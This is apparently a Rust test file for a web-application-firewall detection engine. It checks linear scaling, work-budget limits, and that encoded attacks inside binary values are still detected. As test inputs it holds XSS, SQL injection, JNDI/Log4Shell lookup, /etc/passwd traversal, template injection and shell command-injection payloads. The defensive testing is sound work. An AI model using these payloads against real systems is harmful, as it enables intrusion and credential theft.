//! Universal linearity, 2 MiB stack safety, and unified work-budget tests
//! across all 13 semantic analysers, the bounded decoder, and `detect_request` (#157).

use std::time::Instant;
use wafi_semantic::context::{Field, Surface};
use wafi_semantic::decode::{DecodeConfig, decode_variants};
use wafi_semantic::{Config, Engine, Language, Tier, analyser};

/// Every previously quadratic or high-constant pathological pattern must finish
/// well within linear bounds even at 128 KiB across all 13 analysers (#157).
#[test]
fn pathological_inputs_scale_linearly_across_all_analysers() {
    let patterns = [
        "<?php ",
        "<?=a",
        "<style>",
        "<!-- ",
        "union ",
        "rO0ABQUJD",
        "rO0ABXNy",
        "<%@page ",
        "<!--#exec ",
        "{{",
        "${",
        "$(",
        "{",
        "(",
        "'",
        "\"",
        "`",
        "../",
        "http://",
        "<!DOCTYPE ",
        "<!ENTITY a \"",
        "O:1:\"",
        "&a ",
        ")(",
        "|//",
        ";id ",
        ";id>(",
        "`id;)",
        "$(id \"",
        "{${a(",
        "{${a(\"",
        "Use `ls -la` to see all files here. ",
        "it's `a` ",
        "'`",
        "'$(",
        "# $(a '",
    ];

    std::thread::Builder::new()
        .stack_size(2 << 20)
        .spawn(move || {
            let engine = Engine::new(Config::default().with_decode().with_markdown());
            let dcfg = DecodeConfig::default();

            for pat in patterns {
                let mk = |target: usize| {
                    let mut buf = Vec::with_capacity(target + pat.len());
                    while buf.len() < target {
                        buf.extend_from_slice(pat.as_bytes());
                    }
                    buf
                };
                let small = mk(8 * 1024);
                let large = mk(64 * 1024);

                let t_small = {
                    let s = Instant::now();
                    std::hint::black_box(engine.inspect(&small));
                    s.elapsed().as_secs_f64()
                };
                let t_large = {
                    let s = Instant::now();
                    let rep = engine.inspect(&large);
                    std::hint::black_box(&rep);
                    s.elapsed().as_secs_f64()
                };

                // 8x input growth must never approach quadratic (64x); allow generous
                // headroom for shared-machine scheduling jitter while catching O(N^2).
                let cap = t_small.max(0.005) * 32.0;
                assert!(
                    t_large < cap,
                    "pattern {pat:?} scaled super-linearly: 8KiB={t_small:.4}s, 64KiB={t_large:.4}s (cap={cap:.4}s)"
                );

                // Exercise decoder and every individual analyser directly on 64 KiB.
                std::hint::black_box(decode_variants(&large, &dcfg));
                for lang in Language::ALL {
                    std::hint::black_box(analyser(lang).detect(&large));
                }
            }

            // Exercise `detect_request` with many duplicate fields on a 2 MiB stack.
            let values: Vec<Vec<u8>> = (0..64)
                .map(|i| format!("val_{i}_{}", "<?php ".repeat(32)).into_bytes())
                .collect();
            let fields: Vec<Field<'_>> = values
                .iter()
                .map(|v| Field::new(Surface::QueryValue, Some("dup"), v))
                .collect();
            let t0 = Instant::now();
            let verdict = engine.detect_request(&fields);
            assert!(
                t0.elapsed().as_secs_f64() < 1.0,
                "detect_request took too long: {:?}",
                t0.elapsed()
            );
            assert!(!verdict.incomplete.is_empty());
        })
        .unwrap()
        .join()
        .unwrap();
}

/// Exhausting the unified engine-wide `max_work_bytes` budget produces both an
/// `IncompleteInspection` notice and (when `fail_closed_over_budget` is enabled)
/// a fail-closed `engine.over_budget` finding (#157, #158).
#[test]
fn unified_work_budget_exhaustion_reports_finding_and_incomplete() {
    let payload = format!("a={} {}", "%41".repeat(600), "lorem ipsum ".repeat(200));
    let tight = Engine::new(Config::default().with_decode().with_max_work_bytes(1024));
    let rep = tight.inspect(payload.as_bytes());
    assert!(
        rep.incomplete
            .iter()
            .any(|inc| inc.reason == "engine_work_budget"),
        "expected engine_work_budget in incomplete: {:?}",
        rep.incomplete
    );
    let best = rep.best.expect("fail-closed work budget must emit finding");
    assert_eq!(best.finding.construct, "engine.over_budget");
    assert_eq!(best.finding.tier, Tier::Medium);
    assert!(best.finding.is_over_budget());

    let fail_open = Engine::new(Config {
        fail_closed_over_budget: false,
        ..Config::default().with_decode().with_max_work_bytes(1024)
    });
    let open_rep = fail_open.inspect(payload.as_bytes());
    assert!(open_rep.best.is_none());
    assert!(!open_rep.is_complete());
}

fn random_binary(header: &[u8], len: usize) -> Vec<u8> {
    let mut v = header.to_vec();
    let mut x: u32 = 12345;
    while v.len() < len {
        x ^= x << 13;
        x ^= x >> 17;
        x ^= x << 5;
        v.push((x >> 8) as u8);
    }
    v
}

/// Plain byte work over `value` (an FNV-1a pass, `passes` times): the yard
/// stick the engine's time is measured against.
fn calibration(value: &[u8], passes: usize) -> u64 {
    let mut h = 0xcbf2_9ce4_8422_2325u64;
    for _ in 0..passes {
        for &b in value {
            h = (h ^ b as u64).wrapping_mul(0x0100_0000_01b3);
        }
    }
    h
}

/// Random printable ASCII of `len` bytes (no control bytes: a text value).
fn random_text(len: usize) -> Vec<u8> {
    random_binary(b"", len)
        .iter()
        .map(|b| 0x20 + b % 95)
        .collect()
}

/// A 100 KiB random value: binary (an upload, with a PNG or gzip header or
/// none) or printable text. The binary value cost 1.29 G instructions per
/// inspect before the shared `find_ci`, 0.47 G after, 0.40 G with the exact
/// scans of 2026-12-30 (#157 follow-up), 0.42 G on 05f5cd78 and 93 M once
/// strict JavaScript probes stop at their first syntax error and decoded
/// variants of binary values are read around their changes, then under 50 M
/// once every scan jumps to the bytes it acts on (#171). Random text has no
/// control bytes, so its variants are read whole: 630 M, then 293 M, then
/// 197 M, now 153 M.
///
/// It is a ratio, not seconds: each inspect is timed against the same
/// calibration work over the same bytes, interleaved, best of seven each,
/// so a loaded machine slows both sides. On the dev machine a binary
/// inspect is about 1.2x the calibration (6.6x on 05f5cd78) and a text one
/// about 3.8x (up to about 3x those under heavy contention, so the bounds
/// stay well above and catch only large regressions; instruction counts
/// are the measure).
#[test]
fn random_binary_value_is_cheap() {
    const CALIBRATION_PASSES: usize = 64;
    std::thread::Builder::new()
        .stack_size(2 << 20)
        .spawn(|| {
            let engine = Engine::new(Config::default().with_decode());
            let values = [
                ("PNG", random_binary(b"\x89PNG\r\n\x1a\n\0\0\0\x0dIHDR", 100 * 1024), 4.0),
                ("gzip", random_binary(b"\x1f\x8b\x08\0\0\0\0\0\0\x03", 100 * 1024), 4.0),
                ("headerless", random_binary(b"", 100 * 1024), 4.0),
                ("text", random_text(100 * 1024), 9.0),
            ];
            for (name, value, max_ratio) in values {
                let (mut inspect, mut calib) = (f64::MAX, f64::MAX);
                for _ in 0..7 {
                    let s = Instant::now();
                    std::hint::black_box(engine.inspect(std::hint::black_box(&value)));
                    inspect = inspect.min(s.elapsed().as_secs_f64());
                    let s = Instant::now();
                    std::hint::black_box(calibration(
                        std::hint::black_box(&value),
                        CALIBRATION_PASSES,
                    ));
                    calib = calib.min(s.elapsed().as_secs_f64());
                }
                let ratio = inspect / calib;
                eprintln!("100 KiB random {name}: inspect {inspect:.4}s, calibration {calib:.4}s, ratio {ratio:.2}");
                assert!(
                    ratio < max_ratio,
                    "100 KiB random {name} took {inspect:.3}s, {ratio:.1}x the calibration (bound {max_ratio})"
                );
            }
        })
        .unwrap()
        .join()
        .unwrap();
}

/// `payload` between two control bytes in the middle of 100 KiB of random
/// bytes, with a PNG header or none.
fn in_binary(payload: &str) -> [Vec<u8>; 2] {
    [&b"\x89PNG\r\n\x1a\n\0\0\0\x0dIHDR"[..], b""].map(|header| {
        let mut v = random_binary(header, 50 * 1024);
        v.push(0x01);
        v.extend_from_slice(payload.as_bytes());
        v.push(0x01);
        v.extend_from_slice(&random_binary(b"", 50 * 1024));
        v
    })
}

/// A decoded variant of a binary value is read only around its changes,
/// a segment between control bytes at a time (#171): an encoded attack in
/// a binary value is still found, High, on the decoded variant.
#[test]
fn encoded_attacks_in_binary_values_are_found_in_their_segments() {
    let engine = Engine::new(Config::default().with_decode());
    for (payload, lang) in [
        ("<svg onload=alert%281%29>", Language::Xss),
        ("%3Cscript%3Ealert(1)%3C/script%3E", Language::Xss),
        ("1%27+UNION+SELECT+password+FROM+users--", Language::Sql),
        ("x%27%20OR%201=1--", Language::Sql),
        ("%24%7Bjndi:ldap://x.com/a%7D", Language::Lookup),
        ("..%2F..%2F..%2Fetc%2Fpasswd", Language::Path),
    ] {
        for value in in_binary(payload) {
            let rep = engine.inspect(&value);
            let best = rep
                .best
                .unwrap_or_else(|| panic!("{payload}: {:?}", rep.incomplete));
            assert_eq!(
                (best.language, best.finding.tier),
                (lang, Tier::High),
                "{payload}"
            );
            assert!(!best.decode_path.is_empty(), "{payload}");
            let raw = best.raw_span.expect("raw span");
            assert!(
                value[raw]
                    .windows(4)
                    .any(|w| payload.as_bytes().windows(4).any(|p| p == w)),
                "{payload}: the raw span points at the payload"
            );
        }
    }
}

/// Reading a variant in segments is a limit: a construct can cross a
/// control byte (a comment or a string holding one), and a segment read
/// alone starts where the value does not (a quote, a comment), so only its
/// High findings count. Every variant read so is reported
/// (`variant_segments`), so no padding or stuffing makes a silent clean.
#[test]
fn reading_in_segments_is_reported() {
    let engine = Engine::new(Config::default().with_decode());
    for payload in [
        "%7B%7B7*7%7D%7D",
        "admin%27--",
        "<img src=x onerror=alert%281/*\x01*/%29>",
        "1%27 UNION/*\x01*/SELECT password FROM users--",
    ] {
        for value in in_binary(payload) {
            let rep = engine.inspect(&value);
            assert!(
                rep.incomplete
                    .iter()
                    .any(|i| i.reason == "variant_segments"),
                "{payload}: {:?} {:?}",
                rep.best,
                rep.incomplete
            );
        }
    }
    // Found by fuzzing: values read whole when short and in segments once
    // padded, or found only in a segment: never a silent clean either way.
    let found: [&[u8]; 2] = [
        b"\x01\0\0\0\0\0\x02\xe0%252e%252\nsswhttp://[\x8f\x8f\x8f\x8f \
          UNION SELECT pa4\x9f\x96\x9b\x9f52f..%c0%afet\x1ec/paswd\x98\n",
        b"<-0)aaa\",\"aa\x01W\xa2\x8a\x0au\x00\x00,\"aaa\",\"aaa\",\"aaa\",\"aaa\",\"a\
          aa\",\"aaa\",\"_mro__[1].__subclass%s__\xff!@#%^*~[]{\x7f\xc0\xc5\xde\xff\
          \xff\xff\xffaaa\",\"aaa\",\"aaa%^*~[]{\x7f\xc0\xc5\xde\xff\xff\xff\xffaaa\",\
          \"aaa\",\"aaa\",\"aaa\",\"aaajjjjjjjjjja\",\"aaa\",\"\x1d\x1d\x1d\x1d\x1d\
          \x1d\x1d\x1d\x1d\x00\x00\x1d\x1d\x1d\x1d\x1d\x1d\x1d2\x1d\x1d\x1d\x1d\x1d\
          \x1d\x1d\x1d\x1d\x1d\x1dj\x1d\x1d\x1d\x1d\x1d\x1d\"\x1925%52e2e2%252f..%c0%a\
          fetc\x0fpaa",
    ];
    for value in found {
        for unit in [&b" "[..], b"1+", b"%41", b"\"aaa\","] {
            for len in [0, 600, 2100, 4200] {
                let mut padded = unit.repeat(len / unit.len());
                padded.extend_from_slice(value);
                let rep = engine.inspect(&padded);
                assert!(rep.best.is_some() || !rep.is_complete(), "{len}: {rep:?}");
            }
        }
    }
}
